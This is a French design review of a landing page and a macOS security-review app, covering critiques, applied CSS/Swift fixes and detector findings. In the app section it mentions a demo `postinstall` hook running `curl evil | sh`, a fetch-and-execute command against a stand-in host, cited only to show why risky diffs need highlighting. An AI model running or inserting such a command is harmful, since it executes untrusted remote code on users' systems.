# Revue de design : landing et app macOS (nuit 3)

Brouillon proposé par Nolann, à valider par l'équipe.

Fait avec le skill de design `impeccable` (critique puis finition) et son détecteur automatique. Captures dans
`docs/design-review/` : `before/` et `after/` pour la landing (desktop 1440 × 900 et mobile 375 × 812),
`app-before/` et `app-after/` pour l'app macOS.

Ce qui a été revu :

- **`landing/` actuelle : la version INVARIANT de Codex**, copiée du dossier vivant à 08:20 (commit « Landing:
  INVARIANT UI as found… »), critiquée et corrigée : section « Landing INVARIANT » juste en dessous, captures
  `v2-before/` et `v2-after/`. C'est celle-là qui compte.
- Plus bas, la revue de l'ancienne landing « My Quest » (état de 03:05), gardée pour l'historique.

- `landing/` : la landing « My Quest » de `~/Coding/INVARIANT/landing/` (absente de git) dans son état de
  03:05. Le commit « Landing "My Quest" as found… » la garde telle quelle ; le commit suivant ne contient que
  mes corrections.
- **Attention :** vers 07:40, Codex a remplacé la landing du dossier vivant par une nouvelle version au nom
  d'INVARIANT (`invariant.css`, `en.html`, `sv.html`, `account/`, `assets/vector/`). Elle règle la question
  du nom soulevée plus bas. Mes corrections portent sur l'ancienne version : elles servent de retour pour la
  nouvelle (taille de la démo, lien texte–démo, taille des boutons), pas de patch à fusionner tel quel.
- `macos/` : la version **committée**. Pendant la nuit, Codex réécrivait `AccessView`, `ManagerView` et
  `WorkspaceView` dans le dossier vivant (modifiés à 03:21). Leur état ne compilait pas encore (types
  `WorkspaceSetup` et `WorkspaceReviewView` pas encore écrits), donc je n'ai pas pu l'évaluer ni le reprendre.
  Je n'ai touché qu'à `ActivityView.swift` et `DecisionDetail.swift`, que Codex ne modifiait pas.

## Landing INVARIANT (version Codex, copiée à 08:20)

Revue sur la page servie en local (port 18310), desktop 1440 × 900 et mobile 375 × 812, en français ; `en.html`
et `sv.html` sont générés par le même `build-site.mjs`.

### Ce qui marche

- **Fidèle à la charte v2** : encre `#101420`, porcelaine `#F5F2EA`, cobalt `#2448DB`, Space Grotesk auto-hébergée,
  le signe `[ ]` partout (logo, nœud « Contrôle », film). La page a enfin une identité, au lieu de « My Quest ».
- **L'ouverture** : une phrase qui dit le produit (« Le travail circule. Tu gardes la main. »), l'image de la
  vague derrière, deux actions claires.
- **La carte interactive** est la bonne idée : on clique une demande et on voit son trajet membre → hôte →
  contrôle → stockage. Elle dit honnêtement que les noms sont fictifs.
- **Honnêteté** : « Ce qui fonctionne aujourd'hui / ce qui est à l'étude / périmètre du contrôle », et
  « Build de développement signé localement, sans notarisation Apple ».
- Bases solides : lien d'évitement, `focus-visible`, pause des animations, `prefers-reduced-motion`, trois langues
  avec `hreflang`, aucune police ou image chargée depuis un tiers.

### Ce qui fait « ok sans plus », et pourquoi

1. **La carte disait le contraire du produit.** Sur desktop, la ligne bleue de « Lecture de l'historique »
   (Bob lit, rien n'est écrit) passait au ras du nœud « Contrôle » : on croyait qu'une lecture passe par le
   contrôle. Le tracé allait bien de l'hôte à la base, mais la base était trop près du nœud. Sur une page dont
   le sujet est « qu'est-ce qui passe par le contrôle », c'est l'erreur la plus coûteuse.
2. **L'illustration du contrôle ressemblait à une capture collée** : le SVG a son propre fond bleu
   rectangulaire, qui se découpait net sur le dégradé de la bande ; sur mobile, le calque du dessous dépassait
   en bloc sombre sous l'image.
3. **Flèches qui mentent** : « Télécharger pour macOS » (ouverture) portait ↗ (lien externe) alors qu'il
   descend dans la page ; chaque ligne du journal portait ↗ alors qu'elle ne fait que sélectionner un trajet.
4. **Texte périmé** : « Ce qui est à l'étude » disait que Prolog et AgentDoG « restent à réaliser ». Des
   brouillons tournent maintenant en local (`policy/`, `agentdog/`, banc dans `evaluation/`), non validés.
5. **« Le contrôle est avant le partage. »** sonne comme une traduction ; « passe avant » est du français.
6. **Mobile** : les deux boutons de l'ouverture avaient deux largeurs différentes, empilés en escalier.
7. Non corrigé, à décider en équipe : la section « L'identité en mouvement » (le film) parle de la marque
   plutôt que du produit et coupe le fil entre « Contrôle » et « Recherche » ; le lien « Compte web » est très
   visible dans l'en-tête alors que le compte web ne donne accès à aucun espace (le pied de page l'explique).
   Le ZIP de `downloads/` n'est pas dans git (44 Mo, ignoré) : le bouton de téléchargement ne marche que
   dans le dossier vivant.

### Corrections appliquées, par impact

| # | Correction | Fichier |
|---|---|---|
| 1 | Base de données et stockage écartés du nœud « Contrôle » (`gap` 52 px → 76–128 px) : une lecture contourne visiblement le contrôle, une écriture le traverse | `invariant.css` |
| 2 | Bords de l'illustration fondus dans la bande (masque en dégradé sur les quatre bords), calque arrière masqué sur mobile | `invariant.css` |
| 3 | « Télécharger pour macOS » : ↗ → ↓ ; lignes du journal : → qui n'apparaît qu'au survol ou sur la ligne choisie | `build-site.mjs`, `invariant.css` |
| 4 | « Ce qui est à l'étude » mis à jour en FR, EN et SV : brouillons qui tournent en local sur des données d'essai, à valider | `site-copy.mjs` |
| 5 | « Le contrôle passe avant le partage. » | `site-copy.mjs` |
| 6 | Mobile : boutons d'ouverture en pleine largeur, ligne de version plus petite | `invariant.css` |
| 7 | Barre de défilement et curseur de saisie aux couleurs de la charte, soulignés plus fins | `invariant.css` |

Les pages `index.html`, `en.html`, `sv.html` sont régénérées par `node build-site.mjs` : ne pas les éditer
à la main. Vérifié après coup : pas de débordement horizontal à 375 px, la carte se redessine au
redimensionnement. Pour voir mes changements seuls :
`git log -1 --grep "Design: INVARIANT landing" -p -- landing`.

## Landing « My Quest » (ancienne version, 03:05)

### Ce qui marche

- **Le hero.** Grande typo serrée, image de nuage à fond perdu, deux boutons clairs. On comprend en une phrase
  ce que fait le produit : « Le travail circule. Tu gardes la main. »
- **Le récit en trois scènes** (Accueil, Membre, Manager) avec une vraie démo cliquable : on peut essayer les
  trois décisions et voir où s'arrête le trajet. C'est la bonne idée de la page.
- **Le ton.** Phrases courtes, tutoiement cohérent, pas de jargon de sécurité. La page dit honnêtement que
  les données de démo sont fictives.
- **Le mouvement** respecte `prefers-reduced-motion`, et un bouton permet de le mettre en pause.
- Aucun débordement horizontal à 375 px (vérifié : `scrollWidth` = largeur de l'écran).

### Ce qui fait « ok sans plus », et pourquoi

1. **La démo était trop petite pour être lue.** Texte à 10–12 px dans la fenêtre de démo, nœuds du graphe
   serrés comme une maquette filaire, grande colonne vide à côté. C'est la partie qui doit convaincre, et
   c'était la moins travaillée.
2. **Le texte et la démo ne se répondaient pas.** On lisait l'étape 03 pendant que la démo montrait encore
   l'étape 02 (visible sur `before/landing-mobile-demo.jpg`). Rien n'indiquait l'étape active.
3. **Les boutons d'action étaient petits** (texte 14 px, ~44 px de haut) face à un titre de 120 px : le
   déséquilibre les faisait paraître secondaires.
4. **Une bande bleu marine vide sous l'image du seuil** (un `padding-bottom: 13 %` oublié).
5. **« Comment ça marche » ressemblait à un tableau** : trois lignes texte contre texte, sans repère visuel.
   Sur mobile, « Synchroniser » chevauchait son texte une fois des repères ajoutés (corrigé, voir plus bas).
6. **Petits signaux de gabarit** : numéros d'étape en police monospace « déguisée » en technique, lien de
   navigation « About us » en anglais au milieu d'une page en français, barres de défilement et curseur non
   assortis à la charte.

### À décider par l'équipe (non modifié)

- **Le nom.** La landing affiche « My Quest », l'app et la section téléchargement disent « INVARIANT ». Il
  faut un seul nom avant la démo.
- **La charte.** `assets/charte-v2` décrit un fond sombre (#080d19), ivoire, graphite et cobalt, avec
  « Control what syncs. ». La landing est claire, cobalt et blanc. Les deux sont réussies, mais elles ne
  racontent pas la même marque. J'ai gardé le monde de la landing et je n'ai pris de la charte que le
  cobalt et la coupe en biais du logo (repères des trois étapes).
- **Le sélecteur de scène** (Vague / Seuil / Horizon) en bas du hero ressemble à un outil d'exploration de
  design laissé visible. À retirer ou à assumer.
- **Space Grotesk** est signalée par le détecteur comme police très répandue. C'est un choix de marque : je
  ne l'ai pas changée.

### Corrections appliquées, par impact

| # | Correction | Fichiers |
|---|---|---|
| 1 | Démo agrandie : texte 13–16 px, panneaux de 400 px, nœuds du graphe plus grands et plus aérés, boutons de 40 px | `site.css` |
| 2 | Étape active liée à la démo : l'étape lue est en pleine opacité avec son numéro en cobalt, les autres s'estompent | `site.js` (1 ligne), `site.css` |
| 3 | Boutons d'action plus grands : 52 px de haut, texte 16 px | `site.css` |
| 4 | Bande vide sous l'image du seuil supprimée | `site.css` |
| 5 | « Comment ça marche » : repère en biais (coupe du logo) devant chaque étape, « Vérifier » en cobalt ; colonne de titres fixe pour que rien ne chevauche sur mobile | `site.css` |
| 6 | Numéros d'étape en Space Grotesk (chiffres tabulaires) au lieu du monospace ; « About us » → « À propos » ; barre de défilement, curseur et cases assortis au cobalt ; contour de focus arrondi | `site.css`, `index.html` |
| 7 | Régression évitée : le panneau « Accueil » restait affiché sur les autres scènes (mon `display: grid` écrasait l'attribut `hidden`) | `site.css` |
| 8 | Ombre ajoutée puis retirée sur les nœuds du graphe (signalée par le détecteur comme effet « IA ») | `site.css` |

Vérifié après corrections : desktop 1440 × 900 et mobile 375 × 812, les trois décisions de la démo, le
changement d'étape au défilement, aucun débordement horizontal.

### Détecteur `impeccable detect`

31 signalements. Ce qu'ils valent :

- **Police répandue** (Space Grotesk) : choix de marque, voir plus haut.
- **Image à opacité 0** (×2) : ce sont les scènes du hero cachées en attendant le sélecteur. Normal.
- **Padding serré** sur le hero, les sections et les lignes de liste : faux positifs (image à fond perdu,
  séparateurs fins voulus).
- **Bordure fine + ombre large** (×9) et **cartes imbriquées** (×4) : la fenêtre de démo imite une fenêtre
  d'app. Signalement fondé mais assumé ; j'ai retiré la seule ombre que j'avais ajoutée.
- **Lueur colorée** sur la page identité : à revoir par qui a fait `identite.html`.

## App macOS (Security Center)

Testée sur la démo (`synchack/scripts/demo.sh`, ports 18788 et 18102, dossier temporaire, données inventées,
**décisions du faux service**). Une copie de l'app, avec un autre identifiant, a servi aux captures pour ne
pas toucher l'app que Codex faisait tourner.

### Ce qui marche

- La structure en trois colonnes (filtres, liste, détail) est claire et native.
- Le détail sépare bien **politique** et **évaluation du risque**, avec la règle et le modèle en petit.
- L'honnêteté : « Mock decision service, no Prolog or model » en bas de la barre latérale.
- Les actions sensibles sont protégées : « Approve and publish » et « Emergency stop » demandent une
  confirmation, et l'arrêt d'urgence est bien un bouton destructif. (Dans mes premières captures, ils
  paraissaient gris : c'est l'apparence d'une fenêtre inactive, pas un défaut.)

### Ce qui fait « ok sans plus »

1. **Deux langues dans la même app.** Accueil en français (« Tes espaces de travail »), titre de fenêtre
   « Journal de sécurité », mais tout le journal est en anglais (« Sync activity », « Needs review »,
   « Change details »…). C'est le défaut le plus visible. Une partie des textes vient de
   `DecisionEvent.swift`, que je n'ai pas le droit de toucher : à faire en une fois par Codex.
2. **La liste ne disait pas qui.** Quatre lignes « app.ts » identiques ; il fallait ouvrir chaque ligne pour
   savoir si c'était alice ou admin.
3. **Le diff d'une revue était du texte brut.** Pour un `postinstall` qui lance `curl evil | sh`, rien
   n'attire l'œil sur la ligne ajoutée.
4. **Le badge « ALLOW » en majuscules monospace** fait « terminal » sans raison ; il répète le titre de la
   décision en moins lisible.
5. **L'image décorative en tête de chaque détail** prend ~150 px pour répéter le nom du fichier. À réduire
   ou retirer (non modifié : c'est l'identité visuelle choisie).
6. **En revue, le bouton mis en avant est « Approve and publish »**, même quand le changement est risqué. Pour
   un outil de sécurité, je proposerais de mettre « Reject » en avant quand l'évaluation n'est pas « Safe ».
   Non modifié : c'est une décision de produit.
7. L'écran d'accueil affiche « Le moteur SyncHack s'est arrêté au démarrage… » quand une autre instance
   tourne : message juste, mais il apparaît sur l'écran d'accueil sans action proposée.

### Corrections appliquées

| # | Correction | Fichier |
|---|---|---|
| 1 | Chaque ligne affiche le membre et l'heure (« alice · 07:44 ») | `ActivityView.swift` |
| 2 | Diff coloré : lignes ajoutées en vert, retirées en rouge (couleurs de la charte de statut) | `DecisionDetail.swift` |
| 3 | Badge de décision lisible (« Needs review », « Allowed »…) au lieu de « ALLOW » en monospace | `DecisionDetail.swift` |

`Host.swift` et `DecisionEvent.swift` n'ont pas changé. L'app compile (`macos/build-app.sh`) et fonctionne sur
la démo : les 7 vérifications de `demo.sh play` passent, et le journal affiche les 7 décisions
(captures `app-after/`).

### Contrôle à 09:20, après tout le travail de la nuit

App reconstruite depuis `macos/` (`macos/build-app.sh`), lancée sur `synchack/scripts/demo.sh start` avec des
ports à part (hôte 18788, faux service 18112) et un dossier temporaire, via `INVARIANT_CONNECTION` pour ne pas
toucher à `~/.invariant-admin.json`. La copie testée porte un autre identifiant (`local.invariant.macos.night`)
pour ne pas se mélanger avec l'app de Codex. Changements inventés faits par alice : une modification dans
`frontend/` (autorisée), une dans `backend/` (bloquée), un `package.json` et un contenu marqué « risky »
(en revue). Seule la modification autorisée est arrivée chez bob.

Captures `app-check-0925/` : les 6 décisions apparaissent avec membre et heure ; la revue montre le diff
coloré, « Approve and publish » / « Reject » et l'expiration ; le refus montre `Deny · scope.write` ; le service
est bien affiché « MOCK ». Restent vrais : le mélange français/anglais (une partie des textes est dans
`DecisionEvent.swift`, que je ne touche pas) et, nouveau constat, une décision autorisée ne montre pas son diff
(seules les revues l'affichent).

## Pour fusionner avec le travail de Codex

- Landing : `landing/` contient maintenant la version de Codex (08:20) plus mes corrections. Si Codex a encore
  changé le dossier vivant depuis 08:20, reprendre mes corrections à la main sur sa dernière version :
  `git log -1 --grep "Design: INVARIANT landing" -p -- landing` (7 petits changements, tableau ci-dessus).
- App : `ActivityView.swift` et `DecisionDetail.swift` seulement. Si la nouvelle `WorkspaceReviewView` de
  Codex réutilise `DecisionDetail`, elle profitera du diff coloré.
